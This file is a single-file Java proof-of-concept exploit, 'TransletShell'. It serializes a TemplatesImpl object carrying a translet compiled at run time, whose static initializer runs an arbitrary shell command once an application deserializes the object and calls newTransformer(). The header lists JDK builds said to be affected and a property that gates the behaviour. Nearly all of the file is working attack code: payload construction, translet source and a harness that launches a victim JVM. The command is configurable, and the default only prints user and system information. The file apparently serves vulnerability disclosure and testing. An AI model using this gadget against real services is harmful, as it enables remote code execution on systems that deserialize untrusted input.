/**
 * TransletShell - single-file PoC
 * ===============================
 *
 * Core-Java (java.base + java.xml only) deserialization gadget:
 *   serialized com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl
 *   carrying an XSLTC translet  ->  arbitrary command execution when the
 *   application consumes the object as javax.xml.transform.Templates.
 *
 * Affected in the default configuration: JDK 27 GA (27+35), 26.0.2.1, and every
 * build released before the 2026-10-20 CPU (8u512-b07, 11.0.32, 17.0.20,
 * 21.0.12, 25.0.4).  Gated (needs -Djdk.xml.enableTemplatesImplDeserialization=true)
 * in 8u512-b08, 11.0.33, 17.0.21, 21.0.13, 25.0.5, 27.0.1 and later.
 *
 * Run
 * ---
 *   java poc.java                        # 9+ : single-file source launcher
 *   javac poc.java && java poc           # 8  : compile first
 *
 * Options (append to either form)
 *   -Dpoc.cmd="id"          command the translet executes
 *                           default: "id; uname -sr; echo TRANSLETSHELL_OK" on Linux,
 *                                    "whoami & ver & echo TRANSLETSHELL_OK" on Windows
 *   -Dpoc.marker=<path>     where its output is written
 *                           default: <java.io.tmpdir>/transletshell.txt
 *
 * Nothing is written to disk except the payload (temp dir) and the marker.
 * Requires a JDK (needs javax.tools to compile the translet). No network,
 * no third-party libraries, no external listener.
 */

import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.ObjectInputStream;
import java.io.ObjectOutputStream;
import java.io.OutputStream;
import java.lang.reflect.Field;
import java.net.URI;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.Paths;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import java.util.Properties;

import javax.tools.Diagnostic;
import javax.tools.DiagnosticCollector;
import javax.tools.FileObject;
import javax.tools.ForwardingJavaFileManager;
import javax.tools.JavaCompiler;
import javax.tools.JavaFileObject;
import javax.tools.SimpleJavaFileObject;
import javax.tools.StandardJavaFileManager;
import javax.tools.ToolProvider;

public class poc {

    /** Default translet package: TransformerFactoryImpl.DEFAULT_TRANSLATE_PACKAGE. */
    static final String PKG = "die.verwandlung";
    static final String TRANSLET = "TransletShell";
    static final String GATE = "jdk.xml.enableTemplatesImplDeserialization";

    /**
     * The translet, compiled at run time against the running JDK so the class-file
     * version always matches the deserializing JVM. Code runs in <clinit>, which
     * executes when TemplatesImpl.getTransletInstance() instantiates the class
     * that TransletClassLoader just defined.
     */
    static final String TRANSLET_SRC =
        "package " + PKG + ";\n"
      + "import com.sun.org.apache.xalan.internal.xsltc.DOM;\n"
      + "import com.sun.org.apache.xalan.internal.xsltc.TransletException;\n"
      + "import com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet;\n"
      + "import com.sun.org.apache.xml.internal.serializer.SerializationHandler;\n"
      + "public class " + TRANSLET + " extends AbstractTranslet {\n"
      + "  static {\n"
      + "    try {\n"
      + "      boolean win = System.getProperty(\"os.name\", \"\").toLowerCase().contains(\"win\");\n"
      + "      String marker = System.getProperty(\"poc.marker\");\n"
      + "      if (marker == null) {\n"
      + "        marker = System.getProperty(\"java.io.tmpdir\") + \"/transletshell.txt\";\n"
      + "      }\n"
      + "      String cmd = System.getProperty(\"poc.cmd\");\n"
      + "      if (cmd == null) {\n"
      + "        cmd = win ? \"whoami & ver & echo TRANSLETSHELL_OK\"\n"
      + "                  : \"id; uname -sr; echo TRANSLETSHELL_OK\";\n"
      + "      }\n"
      + "      String[] sh = win ? new String[]{\"cmd.exe\", \"/c\"} : new String[]{\"/bin/sh\", \"-c\"};\n"
      + "      String line = \"(\" + cmd + \") > \\\"\" + marker + \"\\\" 2>&1\";\n"
      + "      Process p = Runtime.getRuntime().exec(new String[]{sh[0], sh[1], line});\n"
      + "      p.waitFor();\n"
      + "    } catch (Throwable t) { t.printStackTrace(); }\n"
      + "  }\n"
      + "  public " + TRANSLET + "() { super(); transletVersion = CURRENT_TRANSLET_VERSION; }\n"
      + "  public void transform(DOM d, SerializationHandler[] h) throws TransletException { }\n"
      + "  public void transform(DOM d,\n"
      + "      com.sun.org.apache.xml.internal.dtm.DTMAxisIterator i,\n"
      + "      SerializationHandler h) throws TransletException { }\n"
      + "}\n";

    // ---------------------------------------------------------------- entry point

    public static void main(String[] args) throws Exception {
        String mode = args.length > 0 ? args[0] : "launch";
        if (mode.equals("victim")) { victim(args); return; }
        if (mode.equals("inner")) { inner(); return; }
        launch(args);
    }

    /**
     * Building the payload needs reflective access to a non-exported java.xml
     * package, so re-exec ourselves with --add-opens. The victim JVMs below are
     * then started WITHOUT any flags, which is what makes the execution credible.
     */
    static void launch(String[] args) throws Exception {
        String[] self = selfCommand();
        if (self == null) {
            System.err.println("cannot locate poc.java/poc.class; run it from its directory");
            System.exit(2);
        }
        List<String> cmd = new ArrayList<String>();
        cmd.add(javaBin());
        if (feature() >= 9) {
            cmd.add("--add-opens=java.xml/com.sun.org.apache.xalan.internal.xsltc.trax=ALL-UNNAMED");
        }
        if (self[0].equals("source")) {
            cmd.add(self[1]);
        } else {
            cmd.add("-cp");
            cmd.add(".");
            cmd.add("poc");
        }
        cmd.add("inner");
        cmd.addAll(Arrays.asList(args));
        ProcessBuilder pb = new ProcessBuilder(cmd).inheritIO();
        System.exit(pb.start().waitFor());
    }

    // ---------------------------------------------------------------- orchestrator

    static void inner() throws Exception {
        System.out.println("== TransletShell PoC ==");
        System.out.println("[*] jdk             : " + System.getProperty("java.version")
                + " (" + System.getProperty("java.vendor") + ", feature " + feature() + ")");
        System.out.println("[*] java.home       : " + System.getProperty("java.home"));

        byte[] translet = compileTranslet();
        System.out.println("[+] translet compiled in memory: " + PKG + "." + TRANSLET
                + ".class (" + translet.length + " bytes, class v" + classVersion(translet) + ")");

        Path dir = Files.createTempDirectory("transletshell");
        Path payload = dir.resolve("templates.bin");
        writePayload(translet, payload);
        System.out.println("[+] payload written : " + payload + " (" + Files.size(payload) + " bytes)");

        String marker = System.getProperty("poc.marker", tmpDirMarker());
        new File(marker).delete();

        // Control: default JVM, no properties. Either it executes (pre-gate build)
        // or it throws UnsupportedOperationException (gated build).
        Run stock = runVictim(payload, "newTransformer", null);
        boolean gated = stock.out.contains("UnsupportedOperationException");
        String verdict;

        if (!gated) {
            verdict = "EXECUTED in the default configuration (no properties set)";
            System.out.println("[*] gate present   : no");
        } else {
            verdict = "gated by default; EXECUTED with -D" + GATE + "=true";
            System.out.println("[*] gate present   : yes (" + GATE + ")");
            System.out.println("[*] re-running the victim with the documented opt-out");
        }

        Run used = stock;
        if (gated) {
            used = runVictim(payload, "newTransformer", "-D" + GATE + "=true");
        }

        boolean executed = used.out.contains("returned normally");
        String markerText = read(new File(marker));

        System.out.println();
        System.out.println("---- victim output ----");
        System.out.print(used.out);
        System.out.println("---- marker (" + marker + ") ----");
        System.out.print(markerText.isEmpty() ? "(absent)\n" : markerText);
        System.out.println("----------------------");
        System.out.println();
        System.out.println("[*] consumer result: " + (executed ? "newTransformer() returned normally" : "did not complete"));
        System.out.println();
        System.out.println("RESULT: " + (executed && !markerText.isEmpty() ? verdict : "FAILED - see output above"));
        System.out.println("[*] payload dir kept for inspection: " + dir);
    }

    // ---------------------------------------------------------------- victim JVM

    /** Runs in a separate, flag-free JVM: a plain ObjectInputStream sink + Templates consumer. */
    static void victim(String[] args) throws Exception {
        System.out.println("[victim] java.version=" + System.getProperty("java.version")
                + "  gate=" + System.getProperty(GATE));
        Object o;
        ObjectInputStream in = new ObjectInputStream(new FileInputStream(args[1]));
        try {
            o = in.readObject();
        } finally {
            in.close();
        }
        System.out.println("[victim] readObject() -> " + o.getClass().getName());
        javax.xml.transform.Templates t = (javax.xml.transform.Templates) o;
        System.out.println("[victim] invoking " + args[2] + "()");
        if (args[2].equals("getOutputProperties")) {
            t.getOutputProperties();
        } else {
            t.newTransformer();
        }
        System.out.println("[victim] " + args[2] + "() returned normally");
    }

    static final class Run {
        int exit;
        String out;
    }

    static Run runVictim(Path payload, String consumer, String opt) throws Exception {
        String[] self = selfCommand();
        List<String> cmd = new ArrayList<String>();
        cmd.add(javaBin());
        if (opt != null) {
            cmd.add(opt);
        }
        cmd.add("-Dpoc.marker=" + System.getProperty("poc.marker", tmpDirMarker()));
        cmd.add("-Dpoc.cmd=" + System.getProperty("poc.cmd", defaultCmd()));
        if (self[0].equals("source")) {
            cmd.add(self[1]);
        } else {
            cmd.add("-cp");
            cmd.add(".");
            cmd.add("poc");
        }
        cmd.add("victim");
        cmd.add(payload.toString());
        cmd.add(consumer);

        ProcessBuilder pb = new ProcessBuilder(cmd).redirectErrorStream(true);
        Process p = pb.start();
        String out = slurp(p.getInputStream());
        Run r = new Run();
        r.exit = p.waitFor();
        r.out = out;
        return r;
    }

    // ---------------------------------------------------------------- payload

    /**
     * Builds the serialized TemplatesImpl. Requires --add-opens for the trax package
     * (see launch()); the field names are the ones TemplatesImpl.readObject() reads.
     */
    static void writePayload(byte[] transletBytes, Path out) throws Exception {
        Class<?> ti = Class.forName("com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl");
        Object tpl = ti.getDeclaredConstructor().newInstance();
        set(ti, tpl, "_name", TRANSLET);
        set(ti, tpl, "_bytecodes", new byte[][]{transletBytes});
        set(ti, tpl, "_class", null);
        set(ti, tpl, "_transletIndex", Integer.valueOf(0));
        set(ti, tpl, "_outputProperties", new Properties());
        ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream(out.toFile()));
        try {
            oos.writeObject(tpl);
        } finally {
            oos.close();
        }
    }

    static void set(Class<?> c, Object o, String name, Object v) throws Exception {
        Field f = c.getDeclaredField(name);
        f.setAccessible(true);
        f.set(o, v);
    }

    // ---------------------------------------------------------------- compilation

    /** Compiles TRANSLET_SRC in memory; returns the class bytes. */
    static byte[] compileTranslet() throws Exception {
        JavaCompiler jc = ToolProvider.getSystemJavaCompiler();
        if (jc == null) {
            throw new IllegalStateException("no system Java compiler found - run this with a JDK, not a JRE");
        }
        final Map<String, ByteArrayOutputStream> classes = new LinkedHashMap<String, ByteArrayOutputStream>();
        DiagnosticCollector<JavaFileObject> diags = new DiagnosticCollector<JavaFileObject>();
        StandardJavaFileManager sfm = jc.getStandardFileManager(diags, null, StandardCharsets.UTF_8);
        ForwardingJavaFileManager<StandardJavaFileManager> mem =
                new ForwardingJavaFileManager<StandardJavaFileManager>(sfm) {
                    public JavaFileObject getJavaFileForOutput(Location location, String className,
                                                               JavaFileObject.Kind kind, FileObject sibling) {
                        final String cn = className;
                        return new SimpleJavaFileObject(
                                URI.create("mem:///" + className.replace('.', '/') + ".class"),
                                JavaFileObject.Kind.CLASS) {
                            public OutputStream openOutputStream() {
                                ByteArrayOutputStream b = new ByteArrayOutputStream();
                                classes.put(cn, b);
                                return b;
                            }
                        };
                    }
                };

        JavaFileObject src = new SimpleJavaFileObject(
                URI.create("string:///" + PKG.replace('.', '/') + "/" + TRANSLET + ".java"),
                JavaFileObject.Kind.SOURCE) {
            public CharSequence getCharContent(boolean ignoreEncodingErrors) {
                return TRANSLET_SRC;
            }
        };

        List<String> opts = Arrays.asList(
                "-proc:none",
                "-nowarn",
                "--add-exports=java.xml/com.sun.org.apache.xalan.internal.xsltc=ALL-UNNAMED",
                "--add-exports=java.xml/com.sun.org.apache.xalan.internal.xsltc.runtime=ALL-UNNAMED",
                "--add-exports=java.xml/com.sun.org.apache.xml.internal.serializer=ALL-UNNAMED",
                "--add-exports=java.xml/com.sun.org.apache.xml.internal.dtm=ALL-UNNAMED");

        Boolean ok = jc.getTask(null, mem, diags, opts, null, Arrays.asList(src)).call();
        if (ok == null || !ok.booleanValue()) {
            StringBuilder sb = new StringBuilder("translet compilation failed:");
            for (Diagnostic<? extends JavaFileObject> d : diags.getDiagnostics()) {
                sb.append("\n  ").append(d.getKind()).append(": ").append(d.getMessage(null));
            }
            throw new IllegalStateException(sb.toString());
        }
        ByteArrayOutputStream b = classes.get(PKG + "." + TRANSLET);
        if (b == null) {
            throw new IllegalStateException("compiler produced no class bytes");
        }
        return b.toByteArray();
    }

    /** Major version of a class file (61 = Java 17, 65 = 21, 69 = 25, 70 = 26, 71 = 27). */
    static int classVersion(byte[] b) {
        return ((b[6] & 0xff) << 8) | (b[7] & 0xff);
    }

    // ---------------------------------------------------------------- helpers

    /** Default marker path in the JVM that will execute the translet. */
    static String tmpDirMarker() {
        String t = System.getProperty("java.io.tmpdir");
        if (t == null || t.isEmpty()) {
            return "/tmp/transletshell.txt";
        }
        return (t.endsWith("/") || t.endsWith("\\")) ? t + "transletshell.txt"
                                                     : t + File.separator + "transletshell.txt";
    }

    /** Default proof command, valid in both cmd.exe and /bin/sh. */
    static String defaultCmd() {
        boolean win = System.getProperty("os.name", "").toLowerCase().contains("win");
        return win ? "whoami & ver & echo TRANSLETSHELL_OK"
                   : "id; uname -sr; echo TRANSLETSHELL_OK";
    }

    /**
     * Locates this program for re-execution. Source mode: the first sun.java.command
     * word ending in ".java". Class mode: a bare main-class name with poc.class in
     * the working directory.
     */
    static String[] selfCommand() {
        String full = System.getProperty("sun.java.command", "");
        if (full.isEmpty()) {
            return null;
        }
        // Source-file launcher records:
        //   jdk.compiler/com.sun.tools.javac.launcher.SourceLauncher <file> <args...>
        if (full.contains("SourceLauncher ")) {
            String rest = full.substring(full.indexOf("SourceLauncher ") + "SourceLauncher ".length());
            int sp = rest.indexOf(' ');
            String file = sp < 0 ? rest : rest.substring(0, sp);
            if (file.endsWith(".java") && new File(file).isFile()) {
                return new String[]{"source", file};
            }
        }
        String s = full;
        while (true) {
            if (s.endsWith(".java") && new File(s).isFile()) {
                return new String[]{"source", s};
            }
            int i = s.lastIndexOf(' ');
            if (i < 0) {
                break;
            }
            s = s.substring(0, i);
        }
        String first = full.split(" ")[0];
        if (!first.contains("/") && !first.contains("\\") && new File("poc.class").isFile()) {
            return new String[]{"class", first};
        }
        return null;
    }

    static String javaBin() {
        String exe = System.getProperty("os.name", "").toLowerCase().contains("win") ? "java.exe" : "java";
        return Paths.get(System.getProperty("java.home"), "bin", exe).toString();
    }

    static int feature() {
        String v = System.getProperty("java.specification.version", "8");
        if (v.startsWith("1.")) {
            v = v.substring(2);
        }
        try {
            return Integer.parseInt(v);
        } catch (NumberFormatException e) {
            return 8;
        }
    }

    static String slurp(java.io.InputStream in) throws Exception {
        ByteArrayOutputStream b = new ByteArrayOutputStream();
        byte[] buf = new byte[8192];
        int n;
        while ((n = in.read(buf)) > 0) {
            b.write(buf, 0, n);
        }
        in.close();
        return new String(b.toByteArray(), StandardCharsets.UTF_8);
    }

    static String read(File f) {
        try {
            return new String(Files.readAllBytes(f.toPath()), StandardCharsets.UTF_8);
        } catch (Exception e) {
            return "";
        }
    }
}
